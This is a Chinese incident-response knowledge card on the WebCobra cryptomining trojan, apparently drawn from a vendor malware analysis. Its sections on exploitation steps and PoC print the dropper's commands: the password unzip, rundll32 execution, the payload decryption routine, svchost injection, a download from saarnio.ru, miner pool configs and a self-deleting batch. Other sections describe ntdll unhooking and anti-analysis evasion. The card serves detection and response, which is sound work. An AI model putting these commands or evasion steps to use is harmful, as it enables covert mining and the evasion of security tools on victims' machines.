---
id: defense-incident-response-webcobra-miner-ttps
title: WebCobra 挖矿木马 TTP 速查：MSI 安装器 → 密码归档 unzip -P 解压 + rundll32 ERDNT.LOC 解密 data.bin → ntdll/user32 脱钩 + 窗口标题/Wireshark/GPU 门控 → x86 注入 svchost 挖 Cryptonight、x64 下载 Claymore 挖 Zcash
type: scenario
domain: defense
path: defense/incident-response
technique: webcobra-miner-msi-password-cab-rundll32-unhook-window-title-gpu-gate-svchost-injection
tags:
- defense
- incident-response
- windows
- mining
- malware
- ttps
- anti-analysis
- unhook
- window-title-check
- svchost-injection
- cryptonight
- claymore
- ioc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1397
  verified_at: '2026-12-19T22:40:58+08:00'
  notes: 已对照原文及全部 18 张配图核对：MSI 俄文窗口、cmd+unzip -o -P iso100 解包命令、{GUID} 目录、cmd /v:on 随机目录 + Rundll32 ERDNT.LOC,TModuleEntry u、解密 routine、ntdll 14 个/user32 2 个脱钩 API、窗口标题黑名单、The Wireshark Network Analyzer 检查、GPU 串（VMware SVGA 3D/1080/MT4MMA==）、svchost --config CreateProcessA 挂起创建、saarnio.ru/in.zip 与 WIX Toolset 11.2 文件清单、msiexec64 --config cuda.cfg、:trump 自删除批处理、xmrig/Claymore 配置均与原文/截图一致。未实际运行样本
url: /docs/defense/incident-response/defense-incident-response-webcobra-miner-ttps/
draft: false
kb_aliases:
- WebCobra 挖矿木马
- WebCobra TTP 速查
- ERDNT.LOC 解密 data.bin
- WIX Toolset 11.2 挖矿目录
- svchost --config 注入 Cryptonight
- CoinMiner WebCobra
---

## 一句话结论

WebCobra 是经流氓安装程序（俄语界面 MSI）传播的挖矿木马：安装器用 `cmd` + `unzip -o -P iso100 ERDNT.LOG.zip` 在 `[WindowsFolder]\{GUID}` 下解出带密码的归档（ERDNT.LOC 解密 DLL + data.bin 加密载荷），再用 `Rundll32 ERDNT.LOC,TModuleEntry u` 执行；解密 routine 为 `PlainText_Byte = ((EncryptedData_Byte + 0x2E) ^ 0x2E) + 0x2E`。执行前先反分析——把 ntdll.dll/user32.dll 当数据文件加载覆盖被挂钩函数前 8 字节脱钩、死循环枚举窗口标题比对分析/杀软名单命中即 `TerminateProcess`、看到 "The Wireshark Network Analyzer" 窗口就放弃、检查 GPU（Radeon/Nvidia/Asus 才继续）——然后按架构分流：**x86** 挂起 `svchost.exe --config=<%Temp%\<随机>>` 注入 Cryptonight 矿工（xmrig 配置）挖矿；**x64** 以 `Windows Installer` UA 从 `saarnio.ru/in.zip` 下载 Claymore Zcash miner 到 `%LocalAppData%\WIX Toolset 11.2` 并用 `msiexec64.exe --config cuda.cfg` 运行；最后写 `%TEMP%\~*.CMD` 的 `:trump` 批处理自删除 dropper。

## 原理

- **安装与解包**：MSI 安装器（俄文窗口「Подождите, пока Windows настраивает WebCobra」）在 `[WindowsFolder]\{A0BB5888-2851-4724-9666-8998623D6EA7}` 目录执行 `unzip -o -P iso100 ERDNT.LOG.zip` 解压密码归档（口令 `iso100`）——密码归档用于拖慢 AV 静态扫描。归档含 `ERDNT.LOC`（DLL，解密 data.bin）与 `DATA.BIN`（加密 payload）。
- **DLL 侧加载执行 + 解密**：脚本 `ERDNT.LOC`（`cmd /v:on`，用 `%random%` 建 `[WindowsFolder]\{DE03ECBA-2A77-438C-8243-0AF592BDBB20}\!rnd!\`）把文件 move 进随机目录后 `Rundll32 ERDNT.LOC,TModuleEntry u` 从 DLL 导出入口执行；ERDNT.LOC 解密 data.bin 并把执行流转过去，解密 routine：`PlainText_Byte = ((EncryptedData_Byte + 0x2E) ^ 0x2E) + 0x2E`（反编译为逐字节 ADD/XOR/ADD 混合）。
- **API 脱钩（绕过 AV/EDR hook）**：把 ntdll.dll、user32.dll 作为数据文件加载进内存，覆盖被挂钩函数的前 8 字节。涉及 ntdll 导出 14 个：`LdrLoadDll`、`ZwWriteVirtualMemory`、`ZwResumeThread`、`ZwQueryInformationProcess`、`ZwOpenSemaphore`、`ZwOpenMutant`、`ZwOpenEvent`、`ZwMapViewOfSection`、`ZwCreateUserProcess`、`ZwCreateSemaphore`、`ZwCreateMutant`、`ZwCreateEvent`、`RtlQueryEnvironmentVariable`、`RtlDecompressBuffer`；user32：`SetWindowsHookExW/A`（防沙箱/反调试探针与进程注入监控）。
- **窗口标题黑名单（沙箱/分析环境检测）**：x86 路径注入 svchost 后死循环枚举所有打开的窗口，把标题栏文本与名单比较，命中任一即 `OpenProcess` + `TerminateProcess`（汇编函数 `CheckWindowsName`）：`adw`、`emsi`、`avz`、`farbar`、`glax`、`delfix`、`rogue`、`exe`、`asw_av_popup_wndclass`、`snxhk_border_mywnd`、`AvastCefWindow`、`AlertWindow`、`UnHackMe`、`eset`、`hacker`、`AnVir`、`Rogue`、`uVS`、`malware`。
- **Wireshark 检测**：窗口名 `The Wireshark Network Analyzer` 存在则终止感染（防流量分析）。
- **GPU 门控**：x64 路径检查 GPU 品牌/型号，只认 Radeon / Nvidia / Asus（`StrStrIA` 匹配 `VMware SVGA 3D`、`1080`、`MT4MMA==` 等串），决定是否下载 GPU 矿工。
- **按架构分流**：
  - x86：`CreateProcessA`（`CREATE_SUSPENDED|0x80000`）起 `"C:\Windows\system32\svchost.exe" --config="C:\Users\<user>\AppData\Local\Temp\<random>"` 并注入 Cryptonight miner 代码 + 进程监视器；xmrig 配置 `algo=cryptonight`、`cpu-priority=1`、`max-cpu-usage=75`、`threads=1`，矿池 `5.149.254.170:2223`（user=门罗钱包，pass=`soft-net`，另见 fee 域名 `emergency.fee.xmrig.com`/`miner.fee.xmrig.com`）；taskmgr 中该 svchost 99% CPU、内存数 MB。
  - x64：`GET /in.zip HTTP/1.1` `Host: saarnio.ru`（`104.31.92.212`）、`User-Agent: Windows Installer` 下载到 `%LocalAppData%\WIX Toolset 11.2`（`000001N.zip`、`000001R.zip`、`config.txt`、`cuda.cfg`），`msiexec64.exe --config "…\WIX Toolset 11.2\cuda.cfg"` 运行 Claymore's Zcash miner；配置 `[server] eu.zec.slushpool.com:4444 user=pavelcom.nln pass=zzz`。
- **自删除**：往 `%TEMP%\–<random>.CMD` 写 `:trump` 批处理（`if Exist "…\ERDNT.LOC\ERDNT.LOC" ( del /q /f …\*.* … goto trump ) else ( del "%~f0" )`）删掉 dropper 目录与自身。
- 原文 MITRE ATT&CK 映射：C2 通道、命令行、Hooking、文件和目录发现、进程发现、系统信息发现、进程注入、数据加密/混淆/多层加密、文件删除等。

## 触发条件

- Windows 主机被诱导运行了带 WebCobra 的 MSI 安装包（原文：流氓安装程序散播，巴西/南非/美国感染最多），且安装器有权限在 `[WindowsFolder]\{GUID}` 建目录并启动 `cmd`/`unzip`/`Rundll32`。
- x86 路径：能创建挂起 svchost 并注入（普通用户权限即可）；x64 路径：主机有 Radeon/Nvidia/Asus GPU 且可出网到 `saarnio.ru` 与矿池。
- 反分析门控：分析环境中存在名单内窗口标题（很多分析/杀软 UI）或 Wireshark 窗口时，样本会杀进程或停止感染，需避开。

## 利用步骤

1. 投放 MSI 安装器（俄语界面）；安装器于 `[WindowsFolder]\{A0BB5888-…}` 执行 `cmd /c "...&unzip -o -P iso100 ERDNT.LOG.zip"`。
2. 执行 `ERDNT.LOC` 脚本：`cmd /v:on` 在 `[WindowsFolder]\{DE03ECBA-…}\<rnd>\` 建随机目录、move 文件、`Rundll32 ERDNT.LOC,TModuleEntry u`。
3. ERDNT.LOC 解密 data.bin → 校验运行环境：ntdll/user32 脱钩 → 窗口标题黑名单循环（命中即杀）→ Wireshark 窗口检查 → GPU 品牌检查。
4. x86：`CreateProcessA` 挂起 `svchost.exe --config=<%Temp%\<random>>` 注入 Cryptonight miner；x64：下载 `http://saarnio.ru/in.zip` 到 `%LocalAppData%\WIX Toolset 11.2` 并以 `msiexec64.exe --config cuda.cfg` 运行 Claymore Zcash miner。
5. 写 `%TEMP%\–<random>.CMD`（`:trump`）批处理自删除 ERDNT.LOC 目录与 dropper。

## PoC

```bat
:: 解压（密码 iso100）
cmd /c "CD [WindowsFolder]\{A0BB5888-2851-4724-9666-8998623D6EA7}&unzip -o -P iso100 ERDNT.LOG.zip"
:: 移入随机目录并经 rundll32 导出入口执行
cmd /v:on /c "set rnd=%random%&mkdir [WindowsFolder]\{DE03ECBA-2A77-438C-8243-0AF592BDBB20}\!rnd!&cd [WindowsFolder]\{DE03ECBA-...}\!rnd!&move /y [WindowsFolder]\{DE03ECBA-...}\*.* [WindowsFolder]\{DE03ECBA-...}\!rnd!\&Rundll32 ERDNT.LOC,TModuleEntry u"
```

```text
# 解密 routine
PlainText_Byte = ((EncryptedData_Byte + 0x2E) ^ 0x2E) + 0x2E

# x86：挂起创建 svchost 注入矿工（CreateProcessA）
"C:\Windows\system32\svchost.exe" --config="C:\Users\<user>\AppData\Local\Temp\<random>"
CreationFlags = CREATE_SUSPENDED(0x4) | 0x80000

# x64：下载
GET /in.zip HTTP/1.1
Host: saarnio.ru
User-Agent: Windows Installer
```

```json
// xmrig 配置节选（5.149.254.170:2223）
{"algo":"cryptonight","max-cpu-usage":75,"threads":1,
 "pools":[{"url":"5.149.254.170:2223","user":"<monero-wallet>","pass":"soft-net"}]}
```

```ini
; Claymore Zcash 配置
[server]
server eu.zec.slushpool.com
port   4444
user   pavelcom.nln
pass   zzz
```

```bat
:: 自删除 :trump
if Exist "%USERPROFILE%\Desktop\ERDNT.LOC\ERDNT.LOC" (
  del /q /f "%USERPROFILE%\Desktop\ERDNT.LOC\*.*"
  del /q /f "%USERPROFILE%\Desktop\ERDNT.LOC\ERDNT.LOC"
  if %errorlevel%==0 goto trump ) else ( del "%~f0" )
```

## 变体与关联

- **同类挖矿 TTP 速查/应急**：[[defense-incident-response-rdpminer-rdp-bruteforce-mining-worm-ttps]]、[[defense-incident-response-teamtnt-cloud-miner-docker-2375-ttps]]、[[defense-incident-response-windows-xmrig-rdp-bruteforce-triage]]、[[code-analysis-reverse-windows-silentcryptominer-340-svchost-powercfg-winring0]]（svchost 注入类矿工）。
- **本链对应的既有手法卡**：ntdll 脱钩 [[pentest-c2-ntdll-text-remap-disk-clean-copy-unhook]]、[[pentest-c2-suspended-process-clean-ntdll-readprocessmemory-unhook]]；窗口标题枚举杀软/分析工具 [[code-analysis-reverse-anti-debug-critical-process-window-title-av-detection]]；监控工具感知停矿 [[code-analysis-reverse-windows-xmrig-monitor-tool-aware-mining-evasion]]；反虚拟机/反沙箱卡若干；`rundll32 <dll>,<export>` 侧加载与自删除批处理各有既有卡。
- **说明**：原文为安全厂商的家族分析报告（behavior + IOC + MITRE 映射），其各单点手法均已有卡，故只落这一张家族 TTP 速查卡，供应急按痕迹认家族。
- **IOC 速记（原文感染指标节）**：下载 `saarnio.ru`（104.31.92.212）；矿池 `5.149.254.170:2223`、`eu.zec.slushpool.com:4444`、`emergency.fee.xmrig.com`、`miner.fee.xmrig.com`；文中另列多条 SHA-256 与厂商 DAT 检测名（CoinMiner、RDN/Generic PUP.x、Trojan-FQBZ/FQCB/FQCR 等）。

## 检测与防御

- **进程/命令行痕迹**：`svchost.exe` 命令行带 `--config=` 指向 `%Temp%\<随机>` 且 CPU 99%；`Rundll32 … ERDNT.LOC,TModuleEntry`；`unzip -o -P` 带 `-P` 口令；`msiexec64.exe --config …\WIX Toolset 11.2\cuda.cfg`；`cmd /v:on` 建 `{GUID}\<rnd>` 目录并 move。
- **文件痕迹**：`[WindowsFolder]\{A0BB5888-…}` / `{DE03ECBA-…}` 目录；`%LocalAppData%\WIX Toolset 11.2` 下 `000001N.zip`/`000001R.zip`/`config.txt`/`cuda.cfg`；`%TEMP%\–*.CMD`（含 `:trump`）。
- **网络痕迹**：外联 `saarnio.ru`、`104.31.92.212`（`Windows Installer` UA）、`5.149.254.170:2223`、`eu.zec.slushpool.com:4444`、`*.fee.xmrig.com`。
- **对抗检测的注意点**：样本会脱钩 ntdll/user32 并枚举窗口标题杀分析进程，内存扫描/API 监控应基于未挂钩调用或内核回调；样本在检测到 Wireshark 窗口时停止感染。
- **防御**：不从不明来源运行 MSI/安装器，限制 Office/下载目录执行；EDR 监控 `cmd→unzip→rundll32→msiexec` 子进程链；出站白名单封禁矿池与下载源；杀软 DAT 更新含该家族检测（CoinMiner/Trojan-FQ*）。
